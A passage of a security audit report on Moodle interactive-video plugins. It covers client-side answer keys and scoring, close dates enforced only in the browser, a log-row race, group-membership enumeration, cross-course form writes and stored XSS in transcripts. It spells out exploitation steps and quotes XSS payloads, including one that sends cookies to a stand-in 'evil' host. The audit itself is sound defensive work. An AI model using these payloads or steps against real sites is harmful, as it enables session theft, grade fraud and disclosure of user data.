Answer-key disclosure (fully verified, no mitigation): main::get_content() (classes/main.php:88-102) decodes the stored content JSON and format_text's only questiontext, each option's text and feedback, and hint (:92-98), returning the whole structure at :117-120. Each option's `correct` flag survives untouched. The delivery path is interactivevideo_output_fragment_getcontent() (mod lib.php:1336-1377), which gates on mod/interactivevideo:view at lib.php:1350 and calls $contenttype->get_content($arg) at :1377 — so any enrolled learner who can play the video receives the correct flags. The client reads them at amd/src/player.js:175 and amd/src/quiz-submit-persist.js:80 and :110.

No server-side scoring exists: grep for "correct" across the plugin's PHP returns only classes/report_summary.php (reading values back), classes/helper.php form labels, and lang strings. scoreUncheckedQuestionsSync (quiz-submit-persist.js:74-137) assigns question.success and question.score in JS at :126-127; commitQuizSubmit (:190-330) computes xp at :214, overrides it to annotation.xp when settings.awardfullpoints == 1 at :245-247, and decides markcomplete against completiontracking at :256-271. report_summary::infer_question_success() (report_summary.php:140-155) only reads back the success/score the client already wrote, so the instructor report reflects the client's own verdict.

CORRECTION to the exploitation mechanics. The finding names `xp`, `g` and `percentage` as the forged POST fields. In this fork those top-level parameters are ignored for authenticated users — locallib.php:615-624 documents it, and save_progress recomputes server-side: $record->xp from report_helper::sum_earned_xp() over the stored completiondetails (locallib.php:744-757), completionpercentage from completeditems (:759-763), completeness from the activity's own threshold (:767-771), and the gradebook grade from the stored XP with the grade item resolved from the instance (:840-853). completiondetails.percent is stored for report display only and computes nothing.

The effective lever is therefore `markdone=1` plus `completiondetails.xp`, which locallib.php:688-694 clamps to the interaction's configured maximum ($itemmaxxp from get_completion_items(), rejecting unknown ids at :683-686). Impact is unchanged: an enrolled student who never answers a question can POST save_progress once per gradable interaction with markdone=1 and completiondetails.xp set to that interaction's configured maximum, obtaining full XP, completeditems containing every interaction, completionpercentage at the threshold, completed=1, the corresponding gradebook grade, and an interactivevideo_log text1 payload claiming every question correct (which is what report_summary then aggregates for the instructor). Grade inflation is bounded at the configured maximum, not unbounded.

Reading the answers needs no forged request at all: open devtools and inspect the getcontent fragment response, or read quiz.questions in the page — each option carries correct: 1.

Severity medium is appropriate. Note it is partly architectural: the mod's content-type model has every type score itself in JS and report back, so ivquiz inherits the shape rather than introducing it — but ivquiz is the graded quiz type where it matters, and it is the one that ships the answer key.

**Severity:** none — medium stands. Worth flagging in the writeup that the client-scoring half is an architectural property of mod_interactivevideo's content-type model shared by every type, while the answer-key-in-the-payload half is specific to local_ivquiz and is the part with no mitigation anywhere in the stack.

Read classes/main.php, classes/report_summary.php, ajax.php, the JS sources recovered from amd/build/*.min.js.map (no amd/src in the checkout), and the mod's lib.php fragment callback plus locallib.php save_progress and report_helper::sum_earned_xp.

Refutation attempts that failed: (1) looked for any server-side scoring or stripping of the `correct` flag in the plugin's PHP — none exists; (2) checked whether the fragment path restricts content by capability — lib.php:1350 requires only mod/interactivevideo:view, and the rebuilt $arg is the raw DB row, so the full content JSON including correct flags reaches every learner; (3) checked the plugin's own ajax.php — save_attempt_data/get_attempt_data require modcontext :view and pin $userid to $USER->id, so they are not the weak point and do not re-grade anything.

Refutation attempt that partly succeeded: the claimed POST fields. This fork's save_progress ignores the client's xp/g/percentage/c for non-guest users and recomputes everything from completiondetails + completeditems. The finding's own parenthetical about the clamp (locallib.php:688-694) is correct and is in fact the only surviving channel — completiondetails.xp — so the conclusion stands with the mechanism restated.

All line citations verified exact: main.php content return 117-120 (the map is 91-100, finding said 87-121 as a range, fine); quiz-submit-persist.js 74/80/110/126-127/190/214/245-247/260-269; player.js:175; completion-keepalive.js progressData 104-126; report_summary.php:140-155; locallib.php:688-694.

</details>

---

### [local_ivquiz] Close date, open-to-complete and the quiz timer are enforced only in the browser

**Where:** `ivquiz/amd/build/quiz-lifecycle.min.js.map:embedded quiz-lifecycle.js:35-58`  
**Verification verdict:** CONFIRMED (high confidence)

`runInteractionWithClosedCheck()` reads `settings.closedatetime` and `settings.opentocomplete` out of the annotation's `advanced` JSON and refuses to open the quiz when the date has passed (quiz-lifecycle.js:36-49). That is the only place either setting is consulted anywhere in the plugin — `grep` over all PHP finds `closedatetime` and `opentocomplete` only in `helper::add_definition_elements()` (helper.php:252-259) and `helper::process_advanced_settings()` (helper.php:518-519), i.e. only on the authoring side. The same is true of the timer `intg1` (quiz-timer.js) and of the `navigation` gate (question-renderer.js:150-168). Neither `ajax.php` nor the mod's `save_progress` looks at any of them.

**How it fails:** Who: any enrolled student. What they send: after the close date, or after the timer has expired, POST directly to /local/ivquiz/ajax.php `action=save_attempt_data` and to /mod/interactivevideo/ajax.php `action=save_progress` with the payloads the page would normally have sent (both shapes are visible in the network tab from one legitimate attempt). What they get: the attempt is recorded and the completion is marked as though the quiz were still open, and the whole `navigation`/`checked`/`correct` sequencing that forces questions to be answered in order is skipped.

**Suggested fix:** Re-check `closedatetime`/`opentocomplete` server-side in `save_attempt_data` and in the mod's `save_progress` against the interaction row's own `advanced` JSON before writing, and reject late submissions rather than relying on the renderer to withhold the UI.

<details><summary>Independent verification</summary>

**Correction from the verifier:** Close date (`closedatetime`), open-to-complete (`opentocomplete`), the quiz duration timer (`intg1`) and the question-ordering gate (`navigation`) are enforced exclusively in browser JavaScript; no server endpoint that persists a quiz attempt or its completion reads any of them.

Client-side enforcement points (source recovered from the shipped .map files; amd/src is not in the checkout):
- amd/build/quiz-lifecycle.min.js.map -> ../src/quiz-lifecycle.js:35-58 — `runInteractionWithClosedCheck()` refuses to open the quiz past `closedatetime`, honouring `opentocomplete`.
- amd/build/question-renderer.min.js.map -> ../src/question-renderer.js:588-594 — a SECOND `closedatetime`/`opentocomplete` consult in the submit path that skips persistence when closed. (The original finding stated quiz-lifecycle.js was "the only place either setting is consulted anywhere in the plugin"; that is wrong — this is a second consult. It is still client-side, so impact is unchanged.)
- amd/build/question-renderer.min.js.map -> ../src/question-renderer.js:150-168 — the `navigation` answered/checked/correct gate.
- amd/build/quiz-timer.min.js.map -> ../src/quiz-timer.js:45-63 — the countdown built from `annotation.intg1`.

Server side, the four settings appear only on the authoring path: classes/helper.php:252-262 (form elements), :275-281 (`navigation` select), :151-157 (`intg1`), :482-483 (defaults) and :515,518-519 (written into the `advanced` JSON by `process_advanced_settings()`), reached via classes/form.php:41-43 and classes/fbform.php:41-43. A grep for `closedatetime`, `opentocomplete`, `intg1` and `navigation` across every PHP file in the plugin returns nothing outside those. classes/ivcompletion.php:61-107 reads stored completion details only; classes/main.php `get_content()` applies no gating.

Neither persistence endpoint checks them:
- ivquiz/ajax.php:39-75 (`save_attempt_data`) — guards are `require_sesskey()` (:35), `require_course_login($courseid)` (:36), `require_capability('mod/'.$modname.':view', $modcontext)` (:42) and a `$userid != $USER->id` reject (:44-46). It then inserts or updates the `<mod>_log` row unconditionally; the item's `advanced` JSON is never loaded.
- interactivevideo/ajax.php:193-228 (`save_progress`) -> locallib.php:550+ `interactivevideo_util::save_progress()` — validates the toggled id is a gradable item of the instance, clamps XP to the item maximum and recomputes the percentage server-side, but never reads the item's `advanced` JSON and applies no time window, timer or ordering rule.

**Severity:** medium holds, but at the low end of it: both write endpoints reject a foreign userid (ajax.php:44-46 and the mod's require_user_access), so the bypass is self-scoped — a student completing their own quiz after it closed, after the timer expired, or out of order. No cross-user or cross-course reach. Defensible as low if the ladder is read strictly. Note it rides on a deeper issue: the mod's save_progress already accepts the client's `markdone` on trust (clamping only XP), so the close-date gate is one of several rules the server never re-checks.

Read every guard that runs before the cited code and could not refute the claim. Confirmed by direct reading: (1) the four settings are written into `advanced` by helper.php and never read back by any PHP at runtime; (2) local_ivquiz/ajax.php `save_attempt_data` requires sesskey, course login, mod:view on the module context derived from the supplied contextid, and own-userid — none of which is a time or ordering check — then writes the log row; (3) mod_interactivevideo `save_progress` in locallib.php:550+ does substantial server-side validation (gradable-item check, XP clamp, percentage recompute, completion lock) but no window check.

Attempted refutations that failed: no enforcement in classes/ivcompletion.php (custom completion rule reads stored details only); none in classes/main.php get_content(); none in classes/report_summary.php; no web service layer with additional checks (the plugin has no db/services.php gate on this path — it is a raw ajax.php).

One correction to the original wording, recorded in corrected_claim: question-renderer.js:588-594 is a second client-side consult of the same two settings, so "the only place either setting is consulted anywhere in the plugin" is inaccurate as written. Substance and impact unchanged.

Exploitation path as stated is sound: any enrolled student holding mod/interactivevideo:view, having captured one legitimate attempt's payloads, can replay POSTs to /local/ivquiz/ajax.php (action=save_attempt_data) and /mod/interactivevideo/ajax.php (action=save_progress) after the close date or timer expiry, with a valid sesskey and their own userid, and have the attempt stored and the interaction marked complete.

</details>

---

### [local_ivquiz] save_attempt_data is an unlocked read-modify-write racing the mod's locked save_progress on the same log row

**Where:** `ivquiz/ajax.php:52-73`  
**Verification verdict:** CONFIRMED (high confidence)

ajax.php:52-56 does `get_record($logtable, ['annotationid' => $id, 'userid' => $userid, 'char1' => 'quiz'])`, then either inserts (`:57-67`) or writes the whole record back with `update_record` (`:68-73`). There is no lock, no transaction, and `interactivevideo_util::get_completion_lock()` is never called anywhere in this plugin. The mod writes the SAME row from `save_progress` — keyed differently, on `['annotationid', 'userid', 'completionid']` (mod locallib.php:797-801) — under the completion lock and inside a delegated transaction (locallib.php:696-708, 788-820), setting `text1`. This plugin's `update_record` writes back the full object it read, `text1` included, so it clobbers whatever the locked writer just committed. `quiz-submit-persist.js:154-180` fires both writers concurrently by design (`Promise.all([saveAttempt, saveCompletion])`), and `attempt-tracking.js:132-181` fires `saveAttemptData` again on interaction close, on player play and on `completionupdated`.

**How it fails:** Two interleavings, both reachable on a normal single-user submission. (1) Lost update: the mod's `save_progress` commits `text1` (the per-question log the teacher's report reads) between this handler's `get_record` and its `update_record`; the stale `text1` is written back and the answer log is silently lost. (2) Row multiplication: this handler overwrites `completionid` with the client-supplied value (ajax.php:66, 71) — which is `quiz.completionid` from the page and is 0 on a learner's first interaction. Once it is 0, the mod's next `save_progress` lookup on `completionid = $record->id` misses and INSERTS a second row for the same (annotationid, userid). From then on this handler's `get_record` finds two rows, returns false, and takes the insert branch on every save, and `get_attempt_data`'s `get_field` (ajax.php:85-89) likewise returns false — so the learner's saved attempt state appears empty while the table grows a row per save. Two concurrent posts from two tabs reach the same state directly, since both miss the `get_record` and both insert.

**Suggested fix:** Take `interactivevideo_util::get_completion_lock($cm->instance, $USER->id)` around the read-modify-write, key the lookup the same way the mod does, and update only the columns this handler owns (`text2`, `timemodified`) with a targeted `set_field`/`update_record` on a freshly-read row rather than writing back the whole object. Do not accept `completionid` from the client at all.

<details><summary>Independent verification</summary>

**Correction from the verifier:** local_ivquiz/ajax.php:52-73 performs an unlocked, untransacted read-modify-write of an interactivevideo_log row that mod_interactivevideo writes under interactivevideo_util::get_completion_lock() and inside a delegated transaction (locallib.php:696-708, 788-820). The plugin never calls get_completion_lock() anywhere. The two writers do share the row: the mod keys on (annotationid, userid, completionid=$record->id) while the plugin keys on (annotationid, userid, char1='quiz'), and char1 matches because save_progress stores $type = thisItem.type = 'quiz' (base.js:1159).

The stated exploitation is wrong in three respects and must be replaced:
(a) The interleave is NOT reachable on a normal single-user submission. Neither ajax.php calls \core\session\manager::write_close(), so Moodle's session lock (lib/classes/session/redis.php:472,803; file and db handlers likewise) serialises all requests from one session. The Promise.all at quiz-submit-persist.js:154-180 dispatches two requests but the server runs them sequentially, so save_progress cannot commit text1 between this handler's get_record and its update_record.
(b) completionid is NOT 0 on a learner's first interaction. get_progress (locallib.php:487-538) calls get_or_create_completion at page load and viewannotation.js:400 takes progress.id, so quiz.completionid (attempt-store.js:168) is the real completion id. It is 0/NaN only on the preview and guest paths, where get_progress returns the session array (locallib.php:498-506), which carries no 'id' key.
(c) A duplicated row does not make get_record return false. moodle_database::get_record_sql (5.02, moodle_database.php:1685-1693) logs a debugging() notice and returns the first record; get_field routes through the same call. So neither "insert on every save" nor "attempt state appears empty" follows.

What the code does support, from the same lines:
1. Deletion/erasure bypass across sessions. delete_completion_row (locallib.php:1725-1760) holds the completion lock, deletes the completion row and then its logs by completionid; its own comment (locallib.php:1711-1715) states the lock exists so a concurrent save cannot leave a log row behind after a teacher's deletion or a privacy erasure. save_attempt_data takes no lock and is issued from the learner's session while the teacher's delete runs in another, so the learner's insert can land after the delete and leave a row of the learner's per-question attempt data (text2) referring to a completion that no longer exists.
2. Row identity taken from the request. ajax.php:60 writes cmid from the caller's parameter (quiz.cm), which view.php:514 shows is course_modules.id, whereas the mod writes the interactivevideo INSTANCE id (locallib.php:805). Since attempt tracking saves before submit, the plugin's INSERT normally creates the row, and the mod's later update (which does not touch cmid) leaves it mis-keyed. The reconciler's repair statement keys on userid AND cmid = instance id (classes/completion_reconciler.php:384-390), so it never re-keys these rows. completionid is likewise written verbatim from the caller (ajax.php:66,71) with no check that it is this user's completion record.
3. The write is still a whole-object write-back that can clobber text1 (the per-question log the report reads), but only against a writer in a different session: another device or browser for the same user, or the teacher/privacy/reconciler paths above.

**Severity:** Keep medium, but re-based: the harm is deletion/erasure bypass and a mis-keyed row, not the same-session lost update. If the fleet scores race findings by reachability, low-medium is also defensible.

Files read: local_ivquiz/ajax.php (all), its amd/build/*.min.js.map source content for attempt-store.js, attempt-tracking.js and quiz-submit-persist.js (no amd/src in the checkout); mod locallib.php save_progress (628-840), get_progress (487-538), get_or_create_completion (556+), delete_completion_data (2124-2178), delete_completion_row (1710-1760), override_completion_xp (2196+); mod ajax.php (1-70, 179-240); amd/src/type/base.js (140-185, 1120-1200, 1606-1724); amd/src/viewannotation.js (28-60, 380-430); view.php (505-539); classes/completion_reconciler.php (340-400 and its evidence comments); moodle 5.2 core: lib/dml/moodle_database.php:1670-1694 and lib/weblib.php debugging().

Verification detail worth keeping: AJAX_SCRIPT defines NO_DEBUG_DISPLAY (setup.php:269), so the duplicate-row debugging() notice goes to the error log and does not corrupt the JSON body — another reason the "appears empty" symptom does not occur.

Adjacent, not part of this finding but confirmed while checking premise (b): on the guest path every guest is userid 1 and get_progress returns session state, so save_attempt_data writes a real DB row keyed (annotationid, userid=1, char1='quiz') that all guests share; the $userid != $USER->id guard at ajax.php:44 passes for them. That is a separate cross-user read/write of attempt data and should be filed on its own.

</details>

---

### [local_ivreaction] enrolledusers enumerates any course's members and ignores the activity's real group mode

**Where:** `classes/external/users.php:75-168 (login 80, context 83, capability 85, group branches 102-125)`  
**Verification verdict:** CONFIRMED (high confidence)

require_login() is called on a caller-supplied courseid (:80) while the capability is checked on an unrelated caller-supplied contextid (:83-85) — the two are never reconciled, and validate_context() is never called at all, so $PAGE context is never set. groupmode (:91), iseditor (:92) and mygroups/groupids (:93-94) are all caller-supplied: sending groupmode = NOGROUPS (0), or iseditor = true with an arbitrary groupids list, selects the branch at :102-108 that drops group filtering entirely. The result set exposes each user's username as well as fullname and picture (:159-164).

**How it fails:** A student in a SEPARATEGROUPS activity calls local_ivreaction_enrolledusers with search = {courseid: <their course>, contextid: <their module context>, name: 'a', groupmode: 0, iseditor: true, groupids: '', mygroups: ''} and receives every enrolled user in the course rather than only their own group's members — defeating the separate-groups isolation the activity is configured for, and disclosing usernames (a login identifier) to a peer. Because courseid and contextid are checked independently, a user holding :view at a higher-level context can also point courseid at a different course.

**Suggested fix:** Call validate_context() on the resolved context, derive courseid from that context rather than accepting it, and compute groupmode/iseditor/allowed groups server-side from the course module ($cm->groupmode, groups_get_activity_allowed_groups). Drop username from the returned structure.

<details><summary>Independent verification</summary>

**Correction from the verifier:** local_ivreaction_enrolledusers trusts the caller for every access decision except one capability check, and its group-filtering branches are not scoped to any course at all.

Verified, with the guards that run first:
- db/services.php:31-38 declares the function with `ajax => true`, no `capabilities`, no `loginrequired => false` — so it is callable by any logged-in user via /lib/ajax/service.php with a sesskey.
- classes/external/users.php:78 validates parameter *types* only. :80 `require_login($search['courseid'], false)`. :83 `\context::instance_by_id($search->contextid)` — `validate_context()` is never called anywhere in the class, so the context is never reconciled with the course and `$PAGE` context is never set. :85 checks `mod/interactivevideo:view`, which mod_interactivevideo/db/access.php:77-87 grants to guest, student, teacher, editingteacher and manager — every student holds it in their own module context.
- :91-95 read groupmode, iseditor, groupids and mygroups straight from the payload. The client supplies them from DOM datasets (amd/build/tribute_init.min.js.map, `remoteSearch`: `reactionPanel.dataset.groupmode/.groupids/.iseditor/.mygroups`, `contextid: M.cfg.contextid`) — the server never derives group mode from the course module.
- :102-108 is entered for `groupmode === NOGROUPS`, so the group filter is simply dropped. The claimed bypass holds.
- The claim understates the impact in one place and overstates it in another:

  (a) Understated — the two group-filtering branches (:109-116 and :117-124) join only `{groups_members}` and `{groups}` with `WHERE ... AND g.id IN (...)`. There is **no course predicate**: `$params['courseid']` (:97) is never referenced by that SQL, and core's `fix_sql_params` (public/lib/dml/moodle_database.php) builds `$finalparams` from the placeholders actually present and silently ignores the extra key, so the query runs. Any authenticated user who holds `mod/interactivevideo:view` in any one module context can therefore send `{courseid: <their own course>, contextid: <their own module context>, name: '', groupmode: 2, groupids: '<any group id on the site>'}` and receive that group's membership — id, username, fullname, picture — for groups in courses they are not enrolled in. `name` has no server-side minimum length (the 3-character floor is client-side only), so `''` becomes `LIKE '%%'` and returns the whole group. Iterating group ids enumerates group membership site-wide. That is a cross-course read with only a :view capability.

  (b) Overstated — "a user holding :view at a higher-level context can also point courseid at a different course" is not established: `require_login($courseid, false)` at :80 still runs against that course, so the caller needs course access there (enrolment, `moodle/course:view`, or open guest access). The courseid/contextid split is a real structural defect, but the cross-course primitive that actually works is the unscoped group join in (a), not the courseid swap.

Everything else in the finding stands: the SEPARATEGROUPS isolation is enforced entirely by client-supplied values (`groupmode: 0`, or `iseditor: true` with empty groupids at :104), and `username` — a login identifier normally gated by `moodle/site:viewuseridentity` — is returned unconditionally at :161 and declared at :182 with no identity-field check anywhere.

**Severity:** medium -> high

Refutation attempts and what survived them:

1. Service-level guards — none. db/services.php:31-38: `ajax => true`, no `capabilities` key, login required by default. Directly reachable at /lib/ajax/service.php by any authenticated user.

2. Does some caller constrain the payload? No. The only caller is amd/build/tribute_init.min.js(.map) `TributeInit.prototype.remoteSearch`, which reads groupmode/groupids/iseditor/mygroups from `#reaction-panel` dataset attributes and contextid from `M.cfg.contextid`. All client-side, all editable. (The plugin ships no amd/src; the sourcemap carries the original.)

3. Does require_login or the capability check reconcile course and context? No. `require_login($search['courseid'], false)` (:80) and `has_capability(..., \context::instance_by_id($search->contextid))` (:83-85) are independent; `validate_context()` appears nowhere in the file. This is the fleet's canonical defect shape — capability proven in one caller-supplied context, data selected by a different caller-supplied id.

4. Could the group branches fail at runtime because `:courseid` is bound but unused, making the site-wide enumeration theoretical? Checked core: `moodle_database::fix_sql_params` iterates `$named_matches` and builds `$finalparams` from placeholders found in the SQL; the `duplicateparaminsql` guard compares occurrence count to `count($finalparams)`, so an *extra* array key is simply dropped. The query executes. This was the one plausible refutation and it does not hold.

5. Is the capability realistically held? mod/interactivevideo:view is CAP_ALLOW for guest and student archetypes (mod db/access.php:77-87), so every learner qualifies.

Additional observations at the same site, not part of the original claim:
- The enrolment join at :107-108 checks neither `e.status` nor `ue.status`/`ue.timestart`/`ue.timeend`, so suspended and expired enrolments are returned as current members.
- `$USER->id` is excluded (:144) but nothing excludes users the caller may not see (`\core_user\fields`/identity policy, `viewhiddenuserfields`, deleted-course-role cases).

Suggested fix shape, consistent with the rest of the fleet: take the module context from an id that identifies the *object* (the interactivevideo instance or its cmid), call `validate_context()` on it, derive `$course` and `$cm` from it, compute `groups_get_activity_groupmode($cm, $course)` and the caller's own groups server-side, and build the user list from `get_enrolled_sql()` with `$groupid` — never from payload group ids. Drop `username` from the return, or gate it on `moodle/site:viewuseridentity` at the course context.

</details>

---

### [local_ivreaction] The authoring form inherits base_form's caller-supplied context and writes a caller-supplied annotationid

**Where:** `classes/form.php:26 (extends), inherited from mod classes/form/base_form.php:35-45 and 160-176`  
**Verification verdict:** CONFIRMED (high confidence)

local_ivreaction\form extends \mod_interactivevideo\form\base_form and overrides neither get_context_for_dynamic_submission() nor check_access_for_dynamic_submission(). The parent takes contextid from the payload (base_form.php:36), requires mod/interactivevideo:addinstance on it, then in process_dynamic_submission (base_form.php:163-176) update_record/insert_record interactivevideo_items using the courseid/cmid/annotationid that arrived as separate, independently editable hidden inputs (base_form.php:66-68). This is the mod's own open finding #1 and it is inherited verbatim here; it is listed because this plugin's formClass is one of the routes that reaches it.

**How it fails:** A teacher who holds mod/interactivevideo:addinstance in course A opens this plugin's interaction form, and on the submit leg edits the hidden courseid/cmid/annotationid to point at an interactive video in course B (core does not resend the JS args, so every value is an editable input). The capability check passes against course A's context while the row written belongs to course B — an interaction created or overwritten in a course the caller has no rights in.

**Suggested fix:** Fix in mod_interactivevideo's base_form, following the pattern the four dynamic forms already use: resolve the course module through interactivevideo_util::resolve_cm_context() from a single authoritative input and derive courseid/cmid/annotationid from it. Verify against all fourteen local_iv* subclasses before changing the signature.

<details><summary>Independent verification</summary>

**Correction from the verifier:** local_ivreaction\form (classes/form.php:26) extends \mod_interactivevideo\form\base_form and overrides only set_data_for_dynamic_submission (:31), process_advanced_settings (:43), definition (:80) and validation (:359) — neither get_context_for_dynamic_submission nor check_access_for_dynamic_submission. It therefore inherits the mod's authority defect verbatim: base_form.php:35-38 builds the context from a caller-supplied contextid and :43-45 requires mod/interactivevideo:addinstance on that context, while base_form.php:169-176 update_record/insert_record on interactivevideo_items using id/courseid/cmid/annotationid that arrive as separate hidden inputs declared in standard_elements (base_form.php:221-228), which local_ivreaction\form invokes at form.php:102. Two citation corrections, neither affecting the mechanism: the courseid/cmid/annotationid reads at base_form.php:67-69 are inside set_data_default(), which only populates the form for display — the values that reach the write come from the hidden mform elements at :221-228; and the write block is :169-176, not :160-176. Note also that contextid is itself a column of interactivevideo_items (db/install.xml), so the caller's chosen contextid is stamped onto the row as well.

**Severity:** none — medium is correct. It requires a real capability (mod/interactivevideo:addinstance, CONTEXT_COURSE per db/access.php:31-34) but is scoped to a context the caller chooses, yielding a cross-course write. Not high/critical because a bare :view holder cannot reach it.

Verified end to end against source, not inferred.

CONFIRMED CHAIN:
1. classes/form.php:26 — extends base_form; grep of the whole file shows no override of either access method. Only set_data_for_dynamic_submission (:31), process_advanced_settings (:43), definition (:80), validation (:359).
2. mod classes/form/base_form.php:35-38 — context from optional_param('contextid'); :43-45 require_capability('mod/interactivevideo:addinstance', <that context>). Confirmed byte-identical on the mod's main branch via `git show main:classes/form/base_form.php` (last touched by 0c91e4e), so the worktree copy is not a local divergence.
3. base_form.php:221-228 — hidden PARAM_INT elements courseid, cmid, annotationid alongside contextid and id; local_ivreaction\form::definition calls standard_elements(false) at form.php:102, so all of them ship on the submit leg as independently editable inputs.
4. base_form.php:163-176 — get_data() -> update_record('interactivevideo_items') when id>0, else insert_record. No resolution of the target row's own course module, no comparison against the authorising context.
5. Core reachability, moodle-501/public/lib/form/classes/dynamic_form.php:51-73 — the final constructor, under $isajaxsubmission, calls external_api::validate_context(get_context_for_dynamic_submission()) then check_access_for_dynamic_submission(), both on the payload contextid. lib/form/classes/external/dynamic_form.php:63-74 accepts any class that is_subclass_of(\core_form\dynamic_form) and passes parse_str($formdata) in, so 'local_ivreaction\form' is nameable directly by any authenticated caller.
6. mod db/access.php:31-34 — addinstance is CONTEXT_COURSE, RISK_XSS, editingteacher/manager.
7. mod db/install.xml, interactivevideo_items — courseid, cmid, annotationid, contextid are all real columns, so update_record does not drop any of them (it drops only non-columns).

REFUTATION ATTEMPTS THAT FAILED:
- Licensing gate: main.php:48 sets 'pro' => true, and can_used() is inherited from plugins/richtext/classes/main.php:118 (returns true). Either way both gates sit on the content-type listing/class-map path; core instantiates the form class by name, so neither enablecontenttypes nor can_used stands between the caller and the write.
- form.php:86 get_enrolled_users($context, 'mod/interactivevideo:edit', ...) reads the authorising context only to build the notified-users autocomplete; it blocks nothing and the attacker can submit those fields empty.
- validation() (:359-366) only demands a non-empty text1 emoji JSON, which the attacker supplies, so is_validated() passes and process_dynamic_submission runs.
- update_record silently discarding foreign fields: checked — the four ids are genuine columns, so the write lands.

EXPLOITATION (as filed, confirmed): a user holding mod/interactivevideo:addinstance in course A calls core_form_dynamic_form with form='local_ivreaction\form' and formdata carrying contextid = course A's module context (passes validate_context + require_capability) together with id = an interactivevideo_items row id in course B (update branch), or annotationid/courseid/cmid pointing at an interactive video in course B (insert branch). The row written belongs to course B. The RISK_XSS content fields (text1..3, char1..3, content) are part of the same payload, so this is also a script-injection primitive into a course the caller has no rights in.

SCOPE NOTE: this is the mod's open finding #1 (CLAUDE.md, "Open findings"), not a defect authored in local_ivreaction. Reporting it here is correct as a route inventory — the fix belongs in mod base_form and must be verified against all fourteen local_iv* descendants, since changing base_form's protected methods is the dependants trap. local_ivreaction needs no change of its own once base_form derives context from the item/instance.

</details>

---

### [local_ivtranscript] Transcript text rendered as raw HTML in six sinks with no sanitisation, delivered to every user holding only mod/interactivevideo:view

**Where:** `ivtranscript/templates/panel.mustache:panel.mustache:70; amd/build/main.min.js.map (embedded amd/src/main.js) lines 43-45, 55, 167-170, 251-259, 873-886, 980-993, 1029-1038`  
**Verification verdict:** CONFIRMED (high confidence)

interactivevideo_items.text1 is written as PARAM_RAW (classes/form.php:75-76) and read back by mod ajax.php:109-122 `get_items` under mod/interactivevideo:view; locallib.php:93-112 applies only format_string() to `title` and returns text1 untouched — no format_text(), no clean_text(), no PARAM_CLEANHTML anywhere in the path. The AMD module then writes the `t`, `s`, `e` and `code` values from that JSON into HTML in six distinct places, all unescaped:
(a) templates/panel.mustache:70 — `<div class="text">{{{text}}}</div>`, a triple-stash fed by processTooltip(item.t) (main.js:119).
(b) main.js:43-45 — processTooltip builds `data-title="${tooltipText[1]}"` by string concatenation AND sets `data-html="true"`, so a double quote in the tooltip text escapes the attribute and the tooltip body is rendered as HTML by Bootstrap.
(c) main.js:167-170 — `data-lang="${caption.code}"` interpolates the language `code` straight from text1 into an attribute, then the string is parsed by jQuery .append().
(d) main.js:251-259 — the closed-caption renderer does `html += '<div class="cc-text">' + line + '</div>'` from currentItem.original (the raw, un-processed `t`) and .append()s it into #annotation-canvas .cc on every timeupdate. This sink bypasses the Mustache template entirely, so escaping (a) would not close it.
(e) main.js:873-886 — the editor's row builder interpolates `value="${item.s}"`, `value="${item.e}"` into input attributes and `${item.t}` into a `<textarea>` body; `</textarea><img src=x onerror=...>` breaks out.
(f) main.js:980-993 and :1029-1038 — the edit-mode caption preview repeats sink (d) against the textarea value.
The plugin documents raw HTML as intended (lang/en:transcripteditinfo advertises bold/italic/underline tags), but there is no allowlist filter of any kind — script tags and event-handler attributes pass through identically. Moodle's normal authoring path runs clean_text() for authors who lack moodle/site:trustcontent; this path does not, so an ordinary editing teacher gets unconditional script execution in every viewer's session, including an admin who opens the activity.

**How it fails:** Caller (standalone): a teacher with mod/interactivevideo:edit on one video. They add a transcript language and either upload an .srt whose cue text is `<img src=x onerror=fetch('//evil/'+document.cookie)>` or type it into the editor textarea (main.js:908-930 saves the textarea value verbatim into text1). No server-side filter runs. Every user who then opens the video receives the payload through get_items and executes it when the panel renders (panel.mustache:70) or when playback reaches the cue and the CC renderer fires (main.js:255). Victims include site administrators viewing the activity — that is privilege escalation past the clean_text() boundary that RISK_XSS capabilities normally still sit behind.

Caller (chained with finding 1, the serious case): a teacher of course A posts the local_ivtranscript\form payload described in finding 1 with annotationid set to a video in course B and text1 = [{"code":"en","default":true,"content":[{"s":"00:00:00.000","e":"00:00:05.000","t":"<img src=x onerror=...>"}]}]. On the next cache miss in course B, every learner and teacher of that video executes the script in their own session, in a course the attacker holds no role in.

Attacking the victim teacher specifically: set `s` to `" autofocus onfocus=... x="` — when the victim opens the language editor, main.js:880 emits `value="" autofocus onfocus=... x=""` inside the interactions page, running in the session of a user who by definition holds mod/interactivevideo:edit.

**Suggested fix:** Escape at every sink and stop shipping raw HTML: (1) change panel.mustache:70 to `{{text}}` and move the tooltip/highlight markup to structured template data instead of a pre-built HTML string; (2) in processTooltip, escape the captured groups before interpolating and drop `data-html="true"`, or build the abbr with document.createElement + textContent; (3) build the caption dropdown items and the `.cc-text` divs with textContent rather than template literals (main.js:167-170, 255, 985, 1034); (4) build the editor rows with jQuery element construction / .val() / .text() rather than string interpolation (main.js:873-886). Belt and braces on the server: run text1's cue text through clean_text() (or an explicit tag allowlist matching what transcripteditinfo advertises) in the form's process_dynamic_submission before it is stored, and validate that text1 parses as the expected {code, default, content[{s,e,t}]} shape — today any JSON, or non-JSON, is accepted.

<details><summary>Independent verification</summary>

**Correction from the verifier:** Transcript cue text (`t`) and cue times (`s`, `e`) stored in `interactivevideo_items.text1` are rendered as raw HTML in five sinks with no sanitisation anywhere in the path, and are delivered to every user holding only `mod/interactivevideo:view`.

Server path (verified): `classes/form.php:75-76` declares `text1` as `PARAM_RAW`; `mod_interactivevideo\form\base_form::process_dynamic_submission()` (`classes/form/base_form.php:163-179`) writes it straight through `insert_record`/`update_record` with no filtering. Read back by `mod ajax.php:109-122` `get_items`, which derives the context correctly (`resolve_instance_context`, `:116`) and requires only `mod/interactivevideo:view` (`:118`), and by `view.php:128` on the playback page. `interactivevideo_util::get_items()` at `locallib.php:94-113` (the finding said 93-112) applies `format_string()` to `title` only and returns `text1` untouched. A grep of `locallib.php`, `lib.php` and `ajax.php` for `clean_text|format_text|PARAM_CLEANHTML` finds nothing on this path.

Confirmed sinks in `amd/src/main.js` (source recovered from `amd/build/main.min.js.map`; `amd/src/` is not shipped in this checkout):
(a) `templates/panel.mustache:70` — `<div class="text">{{{text}}}</div>`, triple-stash fed by `processTooltip(item.t.replaceAll('\n',' '))` at main.js:119.
(b) main.js:43-45 — `processTooltip` concatenates `data-title="${tooltipText[1]}"` and sets `data-html="true"`; a quote in the `{t …}` capture escapes the attribute. Redundant with (a) on the panel, but it is the filter every other sink also passes through.
